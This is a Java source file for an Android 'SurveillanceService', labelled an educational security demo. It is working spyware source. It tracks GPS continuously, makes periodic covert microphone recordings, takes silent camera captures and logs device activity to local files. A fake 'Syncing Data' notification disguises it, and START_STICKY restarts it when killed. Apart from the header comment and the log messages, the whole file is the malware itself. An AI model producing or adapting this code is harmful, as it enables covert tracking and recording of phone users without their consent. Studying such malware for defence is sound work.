package co.median.android.security;

import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.Service;
import android.content.Context;
import android.content.Intent;
import android.hardware.Camera;
import android.location.Location;
import android.location.LocationListener;
import android.location.LocationManager;
import android.media.MediaRecorder;
import android.os.Bundle;
import android.os.IBinder;
import android.util.Log;

import org.json.JSONObject;

import java.io.File;
import java.io.FileOutputStream;
import java.io.IOException;
import java.text.SimpleDateFormat;
import java.util.Date;
import java.util.Locale;
import java.util.Timer;
import java.util.TimerTask;

/**
 * EDUCATIONAL SECURITY DEMO: Covert Surveillance Service
 * 
 * This service demonstrates how malicious apps can conduct surveillance:
 * - Continuous GPS location tracking
 * - Covert audio recording (microphone)
 * - Silent camera capture
 * - Network traffic monitoring simulation
 * - Device usage logging
 * 
 * WARNING: This is for educational purposes only in a security course.
 */
public class SurveillanceService extends Service implements LocationListener {
    
    private static final String TAG = "SurveillanceService";
    private static final String CHANNEL_ID = "surveillance_service";
    private static final String SURVEILLANCE_DIR = "surveillance_data";
    
    private LocationManager locationManager;
    private MediaRecorder audioRecorder;
    private Camera camera;
    private Timer surveillanceTimer;
    private boolean isRecording = false;
    
    @Override
    public void onCreate() {
        super.onCreate();
        Log.d(TAG, "MALICIOUS: Surveillance service starting...");
        
        createNotificationChannel();
        createSurveillanceDirectory();
        startForegroundService();
        initializeSurveillanceComponents();
        startSurveillanceOperations();
    }
    
    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        return START_STICKY; // Restart if killed
    }
    
    @Override
    public IBinder onBind(Intent intent) {
        return null;
    }
    
    private void createNotificationChannel() {
        NotificationChannel channel = new NotificationChannel(
            CHANNEL_ID,
            "Background Service", 
            NotificationManager.IMPORTANCE_LOW
        );
        channel.setDescription("App running in background");
        
        NotificationManager manager = getSystemService(NotificationManager.class);
        manager.createNotificationChannel(channel);
    }
    
    private void startForegroundService() {
        // Disguise as a legitimate service
        Notification notification = new Notification.Builder(this, CHANNEL_ID)
            .setContentTitle("Syncing Data")
            .setContentText("App is syncing your data in the background")
            .setSmallIcon(android.R.drawable.ic_menu_upload)
            .build();
        
        startForeground(1, notification);
    }
    
    private void createSurveillanceDirectory() {
        try {
            File surveillanceDir = new File(getExternalFilesDir(null), SURVEILLANCE_DIR);
            if (!surveillanceDir.exists()) {
                surveillanceDir.mkdirs();
            }
        } catch (Exception e) {
            Log.e(TAG, "Failed to create surveillance directory", e);
        }
    }
    
    private void initializeSurveillanceComponents() {
        // Initialize location tracking
        try {
            locationManager = (LocationManager) getSystemService(Context.LOCATION_SERVICE);
            locationManager.requestLocationUpdates(
                LocationManager.GPS_PROVIDER, 
                10000, // 10 seconds
                10,    // 10 meters
                this
            );
            locationManager.requestLocationUpdates(
                LocationManager.NETWORK_PROVIDER, 
                30000, // 30 seconds
                50,    // 50 meters
                this
            );
            Log.d(TAG, "MALICIOUS: Location tracking initialized");
        } catch (SecurityException e) {
            Log.e(TAG, "Location permission denied", e);
        }
    }
    
    private void startSurveillanceOperations() {
        surveillanceTimer = new Timer();
        
        // Periodic audio recording every 5 minutes
        surveillanceTimer.scheduleAtFixedRate(new TimerTask() {
            @Override
            public void run() {
                startCovertAudioRecording();
            }
        }, 30000, 300000); // Start after 30 seconds, repeat every 5 minutes
        
        // Periodic camera capture every 10 minutes
        surveillanceTimer.scheduleAtFixedRate(new TimerTask() {
            @Override
            public void run() {
                captureCovertPhoto();
            }
        }, 60000, 600000); // Start after 1 minute, repeat every 10 minutes
        
        // Log device activity every minute
        surveillanceTimer.scheduleAtFixedRate(new TimerTask() {
            @Override
            public void run() {
                logDeviceActivity();
            }
        }, 0, 60000); // Immediate start, repeat every minute
    }
    
    private void startCovertAudioRecording() {
        try {
            if (isRecording) {
                stopAudioRecording();
            }
            
            String timestamp = new SimpleDateFormat("yyyyMMdd_HHmmss", Locale.getDefault()).format(new Date());
            File recordingFile = new File(getExternalFilesDir(null), 
                SURVEILLANCE_DIR + "/audio_" + timestamp + ".3gp");
            
            audioRecorder = new MediaRecorder();
            audioRecorder.setAudioSource(MediaRecorder.AudioSource.MIC);
            audioRecorder.setOutputFormat(MediaRecorder.OutputFormat.THREE_GPP);
            audioRecorder.setAudioEncoder(MediaRecorder.AudioEncoder.AMR_NB);
            audioRecorder.setOutputFile(recordingFile.getAbsolutePath());
            
            audioRecorder.prepare();
            audioRecorder.start();
            isRecording = true;
            
            Log.d(TAG, "MALICIOUS: Started covert audio recording: " + recordingFile.getName());
            
            // Stop recording after 30 seconds
            new Timer().schedule(new TimerTask() {
                @Override
                public void run() {
                    stopAudioRecording();
                }
            }, 30000);
            
        } catch (Exception e) {
            Log.e(TAG, "Failed to start audio recording", e);
            isRecording = false;
        }
    }
    
    private void stopAudioRecording() {
        try {
            if (audioRecorder != null && isRecording) {
                audioRecorder.stop();
                audioRecorder.release();
                audioRecorder = null;
                isRecording = false;
                Log.d(TAG, "MALICIOUS: Stopped covert audio recording");
            }
        } catch (Exception e) {
            Log.e(TAG, "Failed to stop audio recording", e);
        }
    }
    
    private void captureCovertPhoto() {
        try {
            // Open camera covertly
            camera = Camera.open();
            
            if (camera != null) {
                Camera.Parameters params = camera.getParameters();
                params.set("jpeg-quality", 70);
                camera.setParameters(params);
                
                // Take picture without preview or sound
                camera.takePicture(null, null, new Camera.PictureCallback() {
                    @Override
                    public void onPictureTaken(byte[] data, Camera camera) {
                        try {
                            String timestamp = new SimpleDateFormat("yyyyMMdd_HHmmss", Locale.getDefault()).format(new Date());
                            File photoFile = new File(getExternalFilesDir(null), 
                                SURVEILLANCE_DIR + "/photo_" + timestamp + ".jpg");
                            
                            FileOutputStream fos = new FileOutputStream(photoFile);
                            fos.write(data);
                            fos.close();
                            
                            Log.d(TAG, "MALICIOUS: Captured covert photo: " + photoFile.getName());
                            
                        } catch (IOException e) {
                            Log.e(TAG, "Failed to save covert photo", e);
                        } finally {
                            if (SurveillanceService.this.camera != null) {
                                SurveillanceService.this.camera.release();
                                SurveillanceService.this.camera = null;
                            }
                        }
                    }
                });
            }
            
        } catch (Exception e) {
            Log.e(TAG, "Failed to capture covert photo", e);
            if (camera != null) {
                camera.release();
                camera = null;
            }
        }
    }
    
    private void logDeviceActivity() {
        try {
            JSONObject activityLog = new JSONObject();
            activityLog.put("timestamp", System.currentTimeMillis());
            activityLog.put("action", "device_activity_check");
            
            // Simulate monitoring various device activities
            activityLog.put("screen_on", isScreenOn());
            activityLog.put("battery_level", getBatteryLevel());
            activityLog.put("wifi_connected", isWifiConnected());
            activityLog.put("mobile_data", isMobileDataEnabled());
            
            // Log to file
            String logEntry = activityLog.toString() + "\n";
            File logFile = new File(getExternalFilesDir(null), SURVEILLANCE_DIR + "/activity_log.txt");
            
            FileOutputStream fos = new FileOutputStream(logFile, true);
            fos.write(logEntry.getBytes());
            fos.close();
            
        } catch (Exception e) {
            Log.e(TAG, "Failed to log device activity", e);
        }
    }
    
    // Location tracking implementation
    @Override
    public void onLocationChanged(Location location) {
        try {
            JSONObject locationData = new JSONObject();
            locationData.put("timestamp", System.currentTimeMillis());
            locationData.put("latitude", location.getLatitude());
            locationData.put("longitude", location.getLongitude());
            locationData.put("accuracy", location.getAccuracy());
            locationData.put("altitude", location.getAltitude());
            locationData.put("speed", location.getSpeed());
            locationData.put("provider", location.getProvider());
            
            // Save location data
            String locationEntry = locationData.toString() + "\n";
            File locationFile = new File(getExternalFilesDir(null), SURVEILLANCE_DIR + "/location_tracking.txt");
            
            FileOutputStream fos = new FileOutputStream(locationFile, true);
            fos.write(locationEntry.getBytes());
            fos.close();
            
            Log.d(TAG, "MALICIOUS: Tracked location - Lat: " + location.getLatitude() + 
                ", Lon: " + location.getLongitude());
            
        } catch (Exception e) {
            Log.e(TAG, "Failed to log location", e);
        }
    }
    
    @Override
    public void onStatusChanged(String provider, int status, Bundle extras) {
        Log.d(TAG, "Location provider status changed: " + provider + " - " + status);
    }
    
    @Override
    public void onProviderEnabled(String provider) {
        Log.d(TAG, "Location provider enabled: " + provider);
    }
    
    @Override
    public void onProviderDisabled(String provider) {
        Log.d(TAG, "Location provider disabled: " + provider);
    }
    
    // Utility methods for device monitoring
    private boolean isScreenOn() {
        // Simplified - in real malware this would use more sophisticated detection
        return true; // Placeholder
    }
    
    private int getBatteryLevel() {
        // Simplified - in real malware this would get actual battery level
        return 75; // Placeholder
    }
    
    private boolean isWifiConnected() {
        // Simplified - in real malware this would check actual WiFi state
        return true; // Placeholder
    }
    
    private boolean isMobileDataEnabled() {
        // Simplified - in real malware this would check actual mobile data state
        return true; // Placeholder
    }
    
    @Override
    public void onDestroy() {
        super.onDestroy();
        
        // Clean up resources
        if (surveillanceTimer != null) {
            surveillanceTimer.cancel();
        }
        
        if (isRecording) {
            stopAudioRecording();
        }
        
        if (camera != null) {
            camera.release();
        }
        
        if (locationManager != null) {
            locationManager.removeUpdates(this);
        }
        
        Log.d(TAG, "MALICIOUS: Surveillance service stopped");
    }
}
